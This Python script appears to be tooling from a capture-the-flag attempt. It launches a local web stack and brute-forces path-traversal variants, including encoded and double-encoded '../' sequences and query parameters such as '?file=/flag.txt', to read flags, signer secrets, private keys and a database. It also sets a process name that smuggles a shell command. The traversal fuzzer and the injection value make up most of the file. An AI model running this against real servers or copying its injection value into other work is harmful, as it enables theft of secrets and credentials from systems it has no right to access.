#!/usr/bin/env python3
from __future__ import annotations

import json
import os
from pathlib import Path
import re
import signal
import subprocess
import time
import urllib.error
import urllib.request

import unauth_ws_surface_probe as uws


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "runtime_file_exposure_probe"
TARGETS = {
    "flag": ["flag.txt", "readflag"],
    "data": ["data/admin-note.txt", "data/whcms.sqlite"],
    "logs": ["logs/uov-selftest.log"],
    "config": ["config/uov_public.bin", "config/uov_meta.json"],
    "run": ["run/signer_secret", "run/uov_private.json"],
    "app": ["app/data/admin-note.txt", "app/logs/uov-selftest.log", "app/config/uov_public.bin"],
}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def configure_stack_harness() -> None:
    uws.OUT = OUT
    uws.RUNTIME = OUT / "runtime"
    uws.SOCK = OUT / "sock" / "whws.sock"
    uws.NAME = f"whcms-codex09-fileexp-{os.getpid()}"
    uws.PROCESS_NAME = "fileexp;printf FILEEXP>&4;.png"


def fetch(base: str, path: str, method: str = "GET") -> dict:
    req = urllib.request.Request(base + path, headers={"User-Agent": "codex-file-exposure-probe"}, method=method)
    opener = urllib.request.build_opener(NoRedirect)
    try:
        resp = opener.open(req, timeout=5)
    except urllib.error.HTTPError as err:
        resp = err
    body = resp.read()
    text = body.decode("utf-8", "replace")
    return {
        "method": method,
        "path": path,
        "status": getattr(resp, "code", None),
        "location": resp.headers.get("Location"),
        "content_type": resp.headers.get("Content-Type"),
        "body_len": len(body),
        "body_sample": text[:900],
        "interesting": classify(body, text),
    }


def classify(body: bytes, text: str) -> list[str]:
    hits = []
    checks = {
        "local_flag": "local-test-flag",
        "flag_shape": "NHNC{",
        "admin_note": "whale account is initialized",
        "selftest_log": '"event":"selftest"',
        "signer_secret_like": None,
        "private_key": "private",
        "sqlite_header": "SQLite format 3",
        "public_key_magic": "WHUOV10",
    }
    low = text.lower()
    for label, needle in checks.items():
        if needle is None:
            continue
        if needle.lower() in low:
            hits.append(label)
    if re.search(rb"\b[0-9a-f]{64}\b", body):
        hits.append("hex64")
    return sorted(set(hits))


def candidate_paths() -> list[str]:
    bases = []
    for group in TARGETS.values():
        bases.extend(group)
    variants = set()
    prefixes = [
        "",
        "/",
        "/assets/",
        "/assets/../",
        "/assets/%2e%2e/",
        "/assets/%2e%2e%2f",
        "/assets/..%2f",
        "/assets/%252e%252e/",
        "/assets/%252e%252e%252f",
        "/public/",
        "/public/../",
        "/static/",
        "/static/../",
    ]
    rels = []
    for target in bases:
        rels.append(target)
        rels.append("../" + target)
        rels.append("../../" + target)
        rels.append("..%2f" + target)
        rels.append("%2e%2e%2f" + target)
        rels.append("..%252f" + target)
        rels.append("%252e%252e%252f" + target)
        rels.append(target.replace("/", "%2f"))
        rels.append(target.replace("/", "%252f"))
    for prefix in prefixes:
        for rel in rels:
            path = prefix + rel
            if not path.startswith("/"):
                path = "/" + path
            variants.add(path)
    variants.update([
        "/public-key/../run/signer_secret",
        "/public-key/%2e%2e/run/signer_secret",
        "/public-key%2f..%2frun%2fsigner_secret",
        "/public-key?path=/run/whcms/signer_secret",
        "/public-key?file=/flag.txt",
    ])
    return sorted(variants)


def main() -> int:
    configure_stack_harness()
    uws.reset_runtime()
    port = uws.free_port()
    proc: subprocess.Popen[bytes] | None = None
    report = {"cases": []}
    try:
        proc = uws.start_stack(port)
        base = f"http://127.0.0.1:{port}"
        for path in candidate_paths():
            row = fetch(base, path)
            if row["status"] not in (404, 400) or row["interesting"]:
                report["cases"].append(row)
        time.sleep(0.3)
        for name in ["web.stderr", "web.stdout"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-4000:] if p.exists() else ""
    finally:
        uws.run(["docker", "rm", "-f", uws.NAME])
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    summary = {
        "candidate_count": len(candidate_paths()),
        "reported_count": len(report["cases"]),
        "interesting_cases": [c for c in report["cases"] if c["interesting"]],
        "non_404_cases_sample": [c for c in report["cases"][:80]],
    }
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
